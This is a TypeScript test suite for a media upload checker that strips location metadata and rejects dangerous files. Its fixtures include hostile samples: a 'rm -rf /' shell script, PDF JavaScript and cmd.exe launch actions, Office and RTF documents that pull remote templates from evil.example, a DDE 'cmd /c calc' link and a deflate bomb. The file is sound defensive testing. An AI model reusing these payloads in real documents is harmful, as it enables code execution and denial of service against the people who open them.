import { deflateSync, crc32 as zlibCrc32 } from "node:zlib";
import { describe, expect, it } from "vitest";
import {
  checkMediaFile,
  type MediaCheckResult,
} from "../runtime/server/media/check/check";
import { exifFacts } from "../runtime/server/media/check/exif";
import {
  box,
  bytesOf,
  fullBox,
  exifTiff,
  gifFile,
  heifFile,
  jpegFile,
  objectStream,
  pdfFile,
  pngChunk,
  pngFile,
  u16be,
  u32be,
  u32le,
  webpFile,
} from "./mediaFiles";
import { zip } from "./workbooks";

/** The checks' answer for a file that passes: its bytes, format, kind and what went. */
async function passes(
  input: Uint8Array,
  kind?: "image" | "video" | "audio" | "document",
): Promise<Extract<MediaCheckResult, { status: "ok" }>> {
  const result = await checkMediaFile(input, kind ? { kind } : {});
  if (result.status !== "ok") {
    throw new Error(`Refused: ${result.reason}`);
  }
  return result;
}

async function refusal(
  input: Uint8Array,
  kind?: "image" | "video" | "audio" | "document",
  limits?: Record<string, number>,
): Promise<string> {
  const result = await checkMediaFile(input, {
    ...(kind ? { kind } : {}),
    ...(limits ? { limits } : {}),
  });
  return result.status === "refused"
    ? result.reason
    : `passed as ${result.format.id}`;
}

describe("checkMediaFile: JPEG", () => {
  it("takes away Exif with its position, XMP, IPTC, comments and what follows the end, and keeps the rest byte for byte", async () => {
    const dirty = jpegFile({
      exif: { gps: true },
      xmp: true,
      iptc: true,
      comment: "made by someone",
      icc: true,
      adobe: true,
      trailing: jpegFile(),
    });
    const result = await passes(dirty, "image");
    expect(result.format.id).toBe("jpeg");
    expect(result.bytes).toEqual(jpegFile({ icc: true, adobe: true }));
    expect(result.cleaned).toEqual([
      "exif",
      "gps",
      "xmp",
      "iptc",
      "comment",
      "trailing",
    ]);
  });

  it("keeps the orientation in an Exif of its own, where Exif was", async () => {
    const turned = await passes(
      jpegFile({ exif: { orientation: 6, gps: true } }),
    );
    expect(turned.bytes).toEqual(jpegFile({ orientationOnly: 6 }));
    const little = await passes(
      jpegFile({ exif: { orientation: 3, littleEndian: true } }),
    );
    expect(little.bytes).toEqual(jpegFile({ orientationOnly: 3 }));
    // The normal orientation needs no Exif at all.
    const upright = await passes(jpegFile({ exif: { orientation: 1 } }));
    expect(upright.bytes).toEqual(jpegFile());
  });

  it("reads a progressive JPEG through its scans, and fill bytes before a marker", async () => {
    const result = await passes(
      jpegFile({ progressive: true, comment: "x", fill: true }),
    );
    expect(result.bytes).toEqual(jpegFile({ progressive: true }));
    expect(result.cleaned).toEqual(["comment"]);
  });

  it("takes away the blocks of other programs", async () => {
    const result = await passes(jpegFile({ otherApp1: true }));
    expect(result.bytes).toEqual(jpegFile());
    expect(result.cleaned).toEqual(["other"]);
  });

  it("refuses a JPEG that ends in its data, or has more pixels than the limit", async () => {
    expect(await refusal(jpegFile({ noEnd: true }))).toBe("unreadable");
    expect(await refusal(jpegFile({ width: 10_000, height: 6_000 }))).toBe(
      "pixels",
    );
    expect(
      await refusal(jpegFile({ width: 100, height: 100 }), undefined, {
        maxPixels: 9_999,
      }),
    ).toBe("pixels");
  });

  it("leaves the file it read untouched", async () => {
    const dirty = jpegFile({ exif: { gps: true }, comment: "x" });
    const copy = dirty.slice();
    await passes(dirty);
    expect(dirty).toEqual(copy);
  });
});

describe("checkMediaFile: PNG", () => {
  it("takes away text, XMP, Exif, time and unknown chunks, and keeps color, transparency and data", async () => {
    const dirty = pngFile({
      text: true,
      xmp: true,
      exif: { gps: true },
      time: true,
      physical: true,
      unknownAncillary: true,
      trailing: bytesOf("PK\x03\x04 a hidden archive"),
    });
    const result = await passes(dirty, "image");
    expect(result.format.id).toBe("png");
    expect(result.bytes).toEqual(pngFile());
    expect(result.cleaned).toEqual([
      "exif",
      "gps",
      "xmp",
      "text",
      "trailing",
      "other",
    ]);
  });

  it("keeps the orientation in an eXIf chunk of its own, with its CRC", async () => {
    const result = await passes(pngFile({ exif: { orientation: 8 } }));
    expect(result.bytes).toEqual(pngFile({ orientationOnly: 8 }));
    const chunk = pngChunk("eXIf", exifTiff({ orientation: 8 }));
    expect(chunk.length).toBeGreaterThan(12);
    // The CRC the cleaning wrote is the one zlib computes.
    const exifAt = indexOf(result.bytes, bytesOf("eXIf"));
    const length = new DataView(result.bytes.buffer).getUint32(exifAt - 4);
    const crc = new DataView(result.bytes.buffer).getUint32(
      exifAt + 4 + length,
    );
    expect(crc).toBe(
      zlibCrc32(result.bytes.subarray(exifAt, exifAt + 4 + length)),
    );
  });

  it("refuses an unknown critical chunk, a PNG without its end, too many frames", async () => {
    expect(await refusal(pngFile({ unknownCritical: true }))).toBe(
      "unreadable",
    );
    expect(await refusal(pngFile({ noEnd: true }))).toBe("unreadable");
    expect(await refusal(pngFile({ frames: 501 }))).toBe("frames");
    expect((await passes(pngFile({ frames: 500 }))).format.id).toBe("png");
  });
});

describe("checkMediaFile: GIF", () => {
  it("takes away comments, plain text and other programs' blocks, and keeps the frames and the loop", async () => {
    const dirty = gifFile({
      loop: true,
      comment: true,
      xmp: true,
      plainText: true,
      otherApplication: true,
      frames: 2,
      trailing: bytesOf("<script>"),
    });
    const result = await passes(dirty, "image");
    expect(result.bytes).toEqual(gifFile({ loop: true, frames: 2 }));
    expect(result.cleaned).toEqual([
      "xmp",
      "comment",
      "text",
      "trailing",
      "other",
    ]);
  });

  it("adds the trailer a GIF ended without, and refuses too many frames or no frame", async () => {
    const result = await passes(gifFile({ noTrailer: true }));
    expect(result.bytes).toEqual(gifFile());
    expect(result.cleaned).toEqual([]);
    expect(await refusal(gifFile({ frames: 501 }))).toBe("frames");
    expect(await refusal(gifFile({ frames: 0, noTrailer: true }))).toBe(
      "unreadable",
    );
  });
});

describe("checkMediaFile: WebP", () => {
  it("takes away EXIF, XMP and unknown chunks, and the extended header stops announcing them", async () => {
    const dirty = webpFile({ exif: { gps: true }, xmp: true, unknown: true });
    const result = await passes(dirty, "image");
    expect(result.bytes).toEqual(webpFile({ extended: true }));
    expect(result.cleaned).toEqual(["exif", "gps", "xmp", "other"]);
  });

  it("takes away what follows the RIFF, and counts an animation's frames", async () => {
    const result = await passes(webpFile({ trailing: bytesOf("more") }));
    expect(result.bytes).toEqual(webpFile());
    expect(result.cleaned).toEqual(["trailing"]);
    expect(await refusal(webpFile({ frames: 501 }))).toBe("frames");
    expect((await passes(webpFile({ frames: 3 }))).format.id).toBe("webp");
  });

  it("refuses a WebP that ends before its RIFF does", async () => {
    const whole = webpFile();
    expect(await refusal(whole.subarray(0, whole.length - 2))).toBe(
      "unreadable",
    );
  });

  it("keeps the orientation in an EXIF chunk of its own, where EXIF was, and the header announces it", async () => {
    const turned = await passes(
      webpFile({ exif: { orientation: 6, gps: true } }),
    );
    expect(turned.bytes).toEqual(webpFile({ orientationOnly: 6 }));
    expect(turned.cleaned).toEqual(["exif", "gps"]);
  });

  it("refuses a WebP without image data: empty, or an extended header alone", async () => {
    expect(await refusal(bytesOf("RIFF", u32le(4), "WEBP"))).toBe("unreadable");
    const header = bytesOf("VP8X", u32le(10), [0, 0, 0, 0], [3, 0, 0, 2, 0, 0]);
    expect(
      await refusal(bytesOf("RIFF", u32le(4 + header.length), "WEBP", header)),
    ).toBe("unreadable");
  });
});

describe("checkMediaFile: AVIF and HEIC", () => {
  it("writes neutral bytes over Exif and XMP in place: no box moves, the image stays", async () => {
    const file = heifFile({ exif: { gps: true }, xmp: true });
    const result = await passes(file.bytes, "image");
    expect(result.format.id).toBe("heic");
    expect(result.cleaned).toEqual(["exif", "gps", "xmp"]);
    expect(result.bytes.length).toBe(file.bytes.length);
    const region = (
      bytes: Uint8Array,
      range?: { start: number; length: number },
    ) =>
      range
        ? bytes.subarray(range.start, range.start + range.length)
        : bytesOf();
    // The image and everything around the metadata are the same bytes.
    expect(region(result.bytes, file.image)).toEqual(
      region(file.bytes, file.image),
    );
    expect(result.bytes.subarray(0, file.exif?.start)).toEqual(
      file.bytes.subarray(0, file.exif?.start),
    );
    // Exif: the offset of its TIFF header, then an empty directory.
    const exif = region(result.bytes, file.exif);
    expect(exifFacts(exif.subarray(4))).toEqual({ hasGps: false });
    expect(new TextDecoder().decode(exif)).not.toContain("Cam");
    // XMP: an empty packet, padded with spaces.
    const xmp = new TextDecoder().decode(region(result.bytes, file.xmp));
    expect(xmp.startsWith('<?xpacket begin="\uFEFF"')).toBe(true);
    expect(xmp.endsWith('<?xpacket end="w"?>')).toBe(true);
    expect(xmp).not.toContain("GPS");
  });

  it("finds the metadata inside idat, in an AVIF", async () => {
    const file = heifFile({ brand: "avif", exif: {}, xmp: true, inIdat: true });
    const result = await passes(file.bytes, "image");
    expect(result.format.id).toBe("avif");
    expect(result.cleaned).toEqual(["exif", "xmp"]);
    const xmp = new TextDecoder().decode(
      result.bytes.subarray(
        file.xmp?.start,
        (file.xmp?.start ?? 0) + (file.xmp?.length ?? 0),
      ),
    );
    expect(xmp).not.toContain("GPS");
  });

  it("refuses metadata made of other items, an image without its size, too many pixels", async () => {
    expect(await refusal(heifFile({ exif: {}, madeOfItems: true }).bytes)).toBe(
      "unreadable",
    );
    expect(await refusal(heifFile({ noSize: true }).bytes)).toBe("unreadable");
    expect(
      await refusal(heifFile({ width: 10_000, height: 6_000 }).bytes),
    ).toBe("pixels");
  });

  it("passes an image without metadata unchanged", async () => {
    const file = heifFile();
    const result = await passes(file.bytes);
    expect(result.bytes).toEqual(file.bytes);
    expect(result.cleaned).toEqual([]);
  });

  it("refuses metadata that overlaps itself or the image, or an id given to two items: written over, it would cost more than the file, or change the image", async () => {
    expect(await refusal(heifFile({ xmp: true, xmpExtents: 2 }).bytes)).toBe(
      "unreadable",
    );
    expect(
      await refusal(heifFile({ exif: {}, exifOverImage: true }).bytes),
    ).toBe("unreadable");
    expect(await refusal(heifFile({ xmp: true, xmpTwice: true }).bytes)).toBe(
      "unreadable",
    );
  });

  it("turns the boxes of other programs into free boxes of the same length: a uuid with XMP, a udta", async () => {
    const file = heifFile();
    const xmpUuid = [
      0xbe, 0x7a, 0xcf, 0xcb, 0x97, 0xa9, 0x42, 0xe8, 0x9c, 0x71, 0x99, 0x94,
      0x91, 0xe3, 0xaf, 0xac,
    ];
    const uuid = box("uuid", xmpUuid, "<x:xmpmeta>GPS 45N</x:xmpmeta>");
    const udta = box("udta", box("\xa9xyz", "+45.4+009.1/"));
    const result = await passes(bytesOf(file.bytes, uuid, udta), "image");
    expect(result.bytes).toEqual(
      bytesOf(
        file.bytes,
        box("free", new Uint8Array(uuid.length - 8)),
        box("free", new Uint8Array(udta.length - 8)),
      ),
    );
    expect(result.cleaned).toEqual(["xmp", "other"]);
  });
});

describe("exifFacts", () => {
  it("keeps what the whole entries of a directory cut short say", () => {
    const tiff = exifTiff({ orientation: 6 });
    // The directory says five entries; the block ends after two.
    tiff.set([0, 5], 8);
    expect(exifFacts(tiff)).toEqual({ orientation: 6, hasGps: false });
  });
});

describe("checkMediaFile: files built to hold the server", () => {
  it("refuses a file whose blocks point past its end", async () => {
    const jpeg = jpegFile();
    // The quantization table says it is far longer than the file.
    const dqt = indexOf(jpeg, bytesOf([0xff, 0xdb]));
    jpeg.set([0xff, 0xf0], dqt + 2);
    expect(await refusal(jpeg)).toBe("unreadable");
    const png = pngFile();
    new DataView(png.buffer).setUint32(33, 0x7ffffff0);
    expect(await refusal(png)).toBe("unreadable");
    const gif = gifFile();
    // The last data sub-block says 255 bytes, and 3 follow.
    gif[gif.length - 5] = 0xff;
    expect(await refusal(gif)).toBe("unreadable");
    const webp = webpFile({ extended: true });
    new DataView(webp.buffer).setUint32(16, 0x00ffffff, true);
    expect(await refusal(webp)).toBe("unreadable");
  });

  it("stops at the bound of extents iloc may list, all its items together", async () => {
    // Extents of no bytes (an offset and a length of size 0) cost nothing in
    // the box: 101 items of 1000 each.
    const items = Array.from({ length: 101 }, (_, index) => [
      ...u16be(index + 1),
      ...u16be(0),
      ...u16be(0),
      ...u16be(1000),
    ]).flat();
    const file = bytesOf(
      box("ftyp", "heic", u32be(0), "mif1", "heic"),
      fullBox(
        "meta",
        0,
        fullBox("hdlr", 0, u32be(0), "pict", new Array(12).fill(0), "\0"),
        fullBox("iloc", 1, [0x00, 0x00], u16be(101), items),
        box(
          "iprp",
          box("ipco", fullBox("ispe", 0, u32be(4), u32be(3))),
          fullBox("ipma", 0, u32be(0)),
        ),
      ),
      box("mdat", "x"),
    );
    expect(await refusal(file)).toBe("unreadable");
  });

  it("stops at the bound of boxes an AVIF or HEIC may have", async () => {
    const free = bytesOf(u32be(8), "free");
    const ipco = box("ipco", ...new Array<Uint8Array>(10_001).fill(free));
    const file = bytesOf(
      box("ftyp", "heic", u32be(0), "mif1", "heic"),
      fullBox("meta", 0, box("iprp", ipco)),
    );
    expect(await refusal(file)).toBe("unreadable");
  });
});

describe("checkMediaFile: the type from the bytes", () => {
  const html = bytesOf("<!DOCTYPE html><html><script>alert(1)</script></html>");
  const svg = bytesOf(
    '<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"><script/></svg>',
  );
  const program = bytesOf("MZ", new Array(64).fill(0));

  it("keeps a file of the family it said, whatever its name: a .jpg that is a WebP is a WebP", async () => {
    const result = await passes(webpFile(), "image");
    expect(result.format).toMatchObject({
      id: "webp",
      type: "image/webp",
      extensions: ["webp"],
    });
  });

  it("refuses a file of another family than it said", async () => {
    expect(await refusal(html, "image")).toBe("not-image");
    expect(await refusal(program, "document")).toBe("not-document");
    expect(await refusal(jpegFile(), "video")).toBe("not-video");
    expect(await refusal(pdfFile(["<< /Type /Catalog >>"]), "image")).toBe(
      "not-image",
    );
  });

  it("refuses markup, SVG and programs, saying they can run code", async () => {
    expect(await refusal(html)).toBe("active");
    expect(await refusal(svg)).toBe("active");
    // An SVG is an image: one that said it is an image hears it can run code.
    expect(await refusal(svg, "image")).toBe("active");
    expect(await refusal(program)).toBe("active");
    expect(await refusal(bytesOf([0x7f], "ELF", new Array(16).fill(0)))).toBe(
      "active",
    );
    expect(await refusal(bytesOf("#!/bin/sh\nrm -rf /"))).toBe("active");
    expect(await refusal(bytesOf("CWS", new Array(8).fill(0)))).toBe("active");
    const utf16 = new Uint8Array([
      0xff,
      0xfe,
      ...Array.from("<html>", (c) => [c.charCodeAt(0), 0]).flat(),
    ]);
    expect(await refusal(utf16)).toBe("active");
  });

  it("refuses the images Mapo does not clean, archives, old Office files, unknown and empty files", async () => {
    expect(
      await refusal(bytesOf("II*\0", new Array(16).fill(0)), "image"),
    ).toBe("image-format");
    expect(await refusal(bytesOf("BM", new Array(16).fill(0)))).toBe(
      "image-format",
    );
    expect(await refusal(bytesOf([0xff, 0x0a], new Array(16).fill(0)))).toBe(
      "image-format",
    );
    expect(
      await refusal(bytesOf("Rar!\x1a\x07\x00", new Array(8).fill(0))),
    ).toBe("archive");
    expect(
      await refusal(
        bytesOf([0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c], new Array(8).fill(0)),
      ),
    ).toBe("archive");
    expect(await refusal(bytesOf([0x1f, 0x8b, 8], new Array(8).fill(0)))).toBe(
      "archive",
    );
    expect(await refusal(zip({ "notes.txt": "hello" }))).toBe("archive");
    expect(await refusal(zip({ "notes.txt": "hello" }), "document")).toBe(
      "not-document",
    );
    const cfb = bytesOf(
      [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1],
      new Array(32).fill(0),
    );
    expect(await refusal(cfb, "document")).toBe("office-legacy");
    expect(await refusal(bytesOf("just some text"))).toBe("unknown");
    expect(await refusal(new Uint8Array())).toBe("empty");
  });

  it("tells videos and sounds apart by their bytes", async () => {
    const ftyp = (major: string, ...compatible: string[]) =>
      bytesOf(
        u32be(16 + compatible.length * 4),
        "ftyp",
        major,
        u32be(0),
        ...compatible,
        u32be(8),
        "mdat",
      );
    expect((await passes(ftyp("isom", "isom", "mp41"))).format.id).toBe("mp4");
    expect((await passes(ftyp("isom", "isom"), "audio")).kind).toBe("audio");
    expect((await passes(ftyp("M4A ", "M4A ", "mp42"))).format.id).toBe("m4a");
    expect((await passes(ftyp("qt  ", "qt  "))).format.id).toBe("mov");
    expect(
      (await passes(bytesOf(u32be(8), "moov", u32be(8), "mdat"))).format.id,
    ).toBe("mov");
    expect((await passes(ftyp("3gp5", "3gp5"))).format.id).toBe("3gp");
    expect(await refusal(ftyp("isom", "isom"), "image")).toBe("not-image");
    // An EBML header: its size, then the DocType element (0x4282) with its length.
    const ebml = (docType: string) =>
      bytesOf(
        [0x1a, 0x45, 0xdf, 0xa3, 0x80 | (3 + docType.length), 0x42, 0x82],
        [0x80 | docType.length],
        docType,
      );
    expect((await passes(ebml("webm"))).format.id).toBe("webm");
    expect((await passes(ebml("matroska"))).format.id).toBe("mkv");
    const ogg = (codec: string) =>
      bytesOf("OggS", new Array(24).fill(0), codec, new Array(8).fill(0));
    expect((await passes(ogg("\x80theora"), "video")).format.id).toBe("ogv");
    expect((await passes(ogg("\x01vorbis"), "audio")).format.id).toBe("ogg");
    expect(await refusal(ogg("OpusHead"), "video")).toBe("not-video");
    expect(
      (await passes(bytesOf("fLaC", new Array(8).fill(0)))).format.id,
    ).toBe("flac");
    expect(
      (await passes(bytesOf("RIFF", [4, 0, 0, 0], "WAVE"))).format.id,
    ).toBe("wav");
    expect(
      (
        await passes(
          bytesOf("ID3", [4, 0, 0, 0, 0, 0, 0], [0xff, 0xfb, 0x90, 0]),
        )
      ).format.id,
    ).toBe("mp3");
    expect(
      (await passes(bytesOf([0xff, 0xfb, 0x90, 0x00], new Array(8).fill(0))))
        .format.id,
    ).toBe("mp3");
    expect(
      (await passes(bytesOf([0xff, 0xf1, 0x50, 0x80], new Array(8).fill(0))))
        .format.id,
    ).toBe("aac");
  });
});

describe("checkMediaFile: PDF", () => {
  const catalog = "<< /Type /Catalog /Pages 2 0 R >>";
  const pages = "<< /Type /Pages /Kids [] /Count 0 >>";

  it("passes a PDF that does not act on its own, unchanged", async () => {
    const file = pdfFile([catalog, pages]);
    const result = await passes(file, "document");
    expect(result.format.id).toBe("pdf");
    expect(result.bytes).toEqual(file);
    expect(result.cleaned).toEqual([]);
  });

  it.each([
    [
      "JavaScript",
      "<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>",
    ],
    [
      "a program launched",
      "<< /Type /Catalog /OpenAction << /S /Launch /F (cmd.exe) >> >>",
    ],
    [
      "embedded files",
      "<< /Type /Catalog /Names << /EmbeddedFiles 3 0 R >> >>",
    ],
    [
      "an attached file",
      "<< /Type /Annot /Subtype /FileAttachment /FS << /EF << /F 4 0 R >> >> >>",
    ],
    ["rich media", "<< /Type /Annot /Subtype /RichMedia >>"],
    ["an XFA form", "<< /Type /Catalog /AcroForm << /XFA 5 0 R >> >>"],
    [
      "a name written with #xx",
      "<< /Type /Catalog /OpenAction << /S /J#61vaScript >> >>",
    ],
  ])("refuses %s", async (_, object) => {
    expect(await refusal(pdfFile([object, pages]))).toBe("pdf-active");
  });

  it("reads past names in strings, comments and the data of streams", async () => {
    const content = "BT /F1 12 Tf (/JavaScript) Tj ET";
    const file = pdfFile([
      catalog,
      pages,
      "<< /Title (About /JavaScript and \\(/JS\\)) /Note <2F4A53> >>\n% /Launch in a comment",
      `<< /Length ${content.length} >>\nstream\n${content}\nendstream`,
    ]);
    expect((await passes(file)).format.id).toBe("pdf");
  });

  it("refuses JavaScript inside an object stream, deflated or not", async () => {
    const objects = bytesOf("6 0 << /S /JavaScript /JS 7 0 R >>");
    expect(
      await refusal(
        pdfFile([
          catalog,
          pages,
          objectStream(deflateSync(objects), "FlateDecode"),
        ]),
      ),
    ).toBe("pdf-active");
    expect(
      await refusal(pdfFile([catalog, pages, objectStream(objects)])),
    ).toBe("pdf-active");
    const clean = bytesOf("6 0 << /Type /Font >>");
    expect(
      (
        await passes(
          pdfFile([
            catalog,
            pages,
            objectStream(deflateSync(clean), "FlateDecode"),
          ]),
        )
      ).format.id,
    ).toBe("pdf");
  });

  it("reads each object from its own header: a false endstream before it hides nothing", async () => {
    // Read from the start, the stream would end at the false `endstream`,
    // and what follows would be a string left open to the end of the file.
    const decoy = "<< /Length 25 >>\nstream\nxx endstream (\nendstream";
    const action = "<< /Type /Action /S /JavaScript /JS (app.alert\\(1\\)) >>";
    expect(await refusal(pdfFile([catalog, pages, decoy, action]))).toBe(
      "pdf-active",
    );
  });

  it("reads each object from its own header: a string left open before it hides nothing", async () => {
    const file = pdfFile([
      "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
      pages,
      "(",
      "<< /S /JavaScript /JS (app.alert\\(1\\)) >>",
      ")",
    ]);
    expect(await refusal(file)).toBe("pdf-active");
  });

  it("finds an object stream that a string left open before it would hide", async () => {
    const objects = deflateSync(bytesOf("6 0 << /S /JavaScript /JS 7 0 R >>"));
    const file = pdfFile([
      catalog,
      pages,
      "(",
      objectStream(objects, "FlateDecode"),
      ")",
    ]);
    expect(await refusal(file)).toBe("pdf-active");
  });

  it("reads each object of an object stream from the position its header gives", async () => {
    // The first object is a string that holds the second's text; a reader
    // reads the second from its own position.
    const objects = bytesOf("6 0 7 2 ( << /S /JavaScript /JS (app) >> )");
    const stream = objectStream(deflateSync(objects), "FlateDecode", {
      count: 2,
      first: 8,
    });
    expect(await refusal(pdfFile([catalog, pages, stream]))).toBe("pdf-active");
  });

  it("refuses an object stream whose count or first position is a reference, which it does not look up", async () => {
    const objects = deflateSync(bytesOf("6 0 << /Type /Font >>"));
    for (const header of [{ first: "9 0 R" }, { count: "9 0 R" }]) {
      const stream = objectStream(objects, "FlateDecode", header);
      expect(await refusal(pdfFile([catalog, pages, stream]))).toBe(
        "unreadable",
      );
    }
  });

  it("refuses a PDF whose objects overlap so much it would be read over and over", async () => {
    // Every object opens a string that holds all the next ones.
    const open = new Array<string>(2_000).fill("(");
    const file = pdfFile([catalog, pages, ...open, ")".repeat(2_000)]);
    expect(await refusal(file)).toBe("unreadable");
  });

  it("refuses an encrypted PDF, even one that opens without a password", async () => {
    const file = pdfFile(
      [catalog, pages],
      "<< /Root 1 0 R /Encrypt 3 0 R /ID [<00><00>] >>",
    );
    expect(await refusal(file)).toBe("pdf-encrypted");
  });

  it("refuses a PDF that cannot be read: an object stream through another filter, past the bound, a stream without its end", async () => {
    const objects = bytesOf("6 0 << /Type /Font >>");
    expect(
      await refusal(pdfFile([catalog, objectStream(objects, "LZWDecode")])),
    ).toBe("unreadable");
    const bomb = deflateSync(new Uint8Array(2_000_000));
    expect(
      await refusal(
        pdfFile([catalog, objectStream(bomb, "FlateDecode")]),
        undefined,
        { maxInflated: 1_000_000 },
      ),
    ).toBe("unreadable");
    expect(
      await refusal(bytesOf("%PDF-1.7\n1 0 obj\n<< /Length 5 >>\nstream\nabc")),
    ).toBe("unreadable");
  });
});

describe("checkMediaFile: Office and OpenDocument", () => {
  /** An Office document of the folder's kind, with the type its main part declares. */
  const office = (
    folder: "word" | "xl" | "ppt",
    parts: Record<string, string> = {},
    mainType: string = MAIN_TYPES[folder],
  ) =>
    zip({
      "[Content_Types].xml": `<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/${MAIN_PARTS[folder]}" ContentType="${mainType}"/></Types>`,
      [MAIN_PARTS[folder]]: "<x/>",
      ...parts,
    });

  it("passes Word, Excel and PowerPoint documents, charts' workbooks and printer settings included", async () => {
    expect((await passes(office("word"), "document")).format.id).toBe("docx");
    const xlsx = office("xl", {
      "xl/printerSettings/printerSettings1.bin": "devmode",
    });
    expect((await passes(xlsx)).format.id).toBe("xlsx");
    const pptx = office("ppt", {
      "ppt/embeddings/Microsoft_Excel_Worksheet.xlsx": "chart data",
    });
    expect((await passes(pptx)).format.id).toBe("pptx");
  });

  it("refuses a document whose type says it has macros", async () => {
    const docm = office(
      "word",
      {},
      "application/vnd.ms-word.document.macroEnabled.main+xml",
    );
    expect(await refusal(docm, "document")).toBe("macros");
  });

  it.each([
    [
      "macros under the type of a document without",
      "word",
      "word/vbaProject.bin",
    ],
    ["Excel 4 macro sheets", "xl", "xl/macrosheets/sheet1.xml"],
    ["ActiveX controls", "word", "word/activeX/activeX1.xml"],
    ["an embedded OLE object", "ppt", "ppt/embeddings/oleObject1.bin"],
  ] as const)("refuses a document with %s", async (_, folder, part) => {
    expect(await refusal(office(folder, { [part]: "code" }), "document")).toBe(
      "macros",
    );
  });

  it("reads an OpenDocument by its mimetype, and refuses its Basic and scripts", async () => {
    const odt = zip({
      mimetype: "application/vnd.oasis.opendocument.text",
      "content.xml": "<office/>",
    });
    expect((await passes(odt, "document")).format.id).toBe("odt");
    const ods = zip({
      mimetype: "application/vnd.oasis.opendocument.spreadsheet",
      "content.xml": "<office/>",
      "Basic/Standard/Module1.xml": "Sub Main",
    });
    expect(await refusal(ods)).toBe("macros");
    const odg = zip({
      mimetype: "application/vnd.oasis.opendocument.graphics",
      "content.xml": "<office/>",
    });
    expect(await refusal(odg)).toBe("unknown");
    const epub = zip({
      mimetype: "application/epub+zip",
      "content.opf": "<package/>",
    });
    expect(await refusal(epub)).toBe("archive");
  });

  it("refuses a document whose ZIP directory is damaged, or kept in ZIP64, not read here", async () => {
    const file = office("word");
    new DataView(file.buffer).setUint32(file.length - 22 + 16, 3, true);
    expect(await refusal(file)).toBe("unreadable");
    const zip64 = office("word");
    // The end record leaves its count to a ZIP64 record.
    new DataView(zip64.buffer).setUint16(zip64.length - 22 + 10, 0xffff, true);
    expect(await refusal(zip64)).toBe("unreadable");
  });

  /** Relationships of a part, as an Office document writes them. */
  const relationships = (...entries: string[]) =>
    `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${entries.join("")}</Relationships>`;
  const TYPE =
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships";

  it("refuses a document that loads a template or an object from a server as it opens", async () => {
    const template = `<Relationship Id="rId1" Type="${TYPE}/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>`;
    expect(
      await refusal(
        office("word", {
          "word/_rels/settings.xml.rels": relationships(template),
        }),
        "document",
      ),
    ).toBe("external");
    // Written to hide: a reference for a letter, a `>` in a value before it.
    const hidden = `<Relationship Id="rId1" Target="\\\\share.example\\t>x.dotm" TargetMode="&#69;xternal" Type="${TYPE}/attachedTemplate"/>`;
    expect(
      await refusal(
        office("word", {
          "word/_rels/settings.xml.rels": relationships(hidden),
        }),
        "document",
      ),
    ).toBe("external");
    const ole = `<Relationship Id="rId9" Type="${TYPE}/oleObject" Target="mhtml:https://evil.example/x.html!x-usc:https://evil.example/x.html" TargetMode="External"/>`;
    expect(
      await refusal(
        office("word", { "word/_rels/document.xml.rels": relationships(ole) }),
        "document",
      ),
    ).toBe("external");
  });

  it("passes a document's links, and a template on its author's own disk", async () => {
    const link = `<Relationship Id="rId5" Type="${TYPE}/hyperlink" Target="https://museo.example/" TargetMode="External"/>`;
    const local = `<Relationship Id="rId1" Type="${TYPE}/attachedTemplate" Target="file:///C:\\Users\\a\\Templates\\Carta.dotx" TargetMode="External"/>`;
    const docx = office("word", {
      "word/_rels/document.xml.rels": relationships(link),
      "word/_rels/settings.xml.rels": relationships(local),
    });
    expect((await passes(docx, "document")).format.id).toBe("docx");
  });

  it("refuses a workbook's DDE links, and embedded documents with macros", async () => {
    const dde = office("xl", {
      "xl/externalLinks/externalLink1.xml":
        '<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>',
    });
    expect(await refusal(dde, "document")).toBe("external");
    const pptx = office("ppt", {
      "ppt/embeddings/Microsoft_Excel_Macro-Enabled_Worksheet.xlsm": "macros",
    });
    expect(await refusal(pptx, "document")).toBe("macros");
  });
});

/** The main part of an Office document, by its folder. */
const MAIN_PARTS = {
  word: "word/document.xml",
  xl: "xl/workbook.xml",
  ppt: "ppt/presentation.xml",
} as const;
/** The type the main part of an Office document declares, by its folder. */
const MAIN_TYPES = {
  word: "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
  xl: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
  ppt: "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml",
} as const;

describe("checkMediaFile: RTF", () => {
  it("passes a document without objects, and refuses one with an object", async () => {
    expect(
      (
        await passes(
          bytesOf("{\\rtf1\\ansi Hello \\\\object world}"),
          "document",
        )
      ).format.id,
    ).toBe("rtf");
    expect(
      await refusal(bytesOf("{\\rtf1 {\\object\\objemb {\\*\\objdata 0102}}}")),
    ).toBe("macros");
    expect(await refusal(bytesOf("{\\rtf1 {\\*\\objdata 0102}}"))).toBe(
      "macros",
    );
    // An odd run of backslashes: a written backslash, then a control word.
    expect(await refusal(bytesOf("{\\rtf1 \\\\\\object}"))).toBe("macros");
  });

  it("refuses a document that names a template, which Word loads with its macros", async () => {
    expect(
      await refusal(
        bytesOf("{\\rtf1{\\*\\template http://evil.example/t.dotm} Hello}"),
      ),
    ).toBe("external");
  });
});

function indexOf(bytes: Uint8Array, needle: Uint8Array): number {
  for (let at = 0; at + needle.length <= bytes.length; at += 1) {
    if (needle.every((byte, index) => bytes[at + index] === byte)) return at;
  }
  return -1;
}
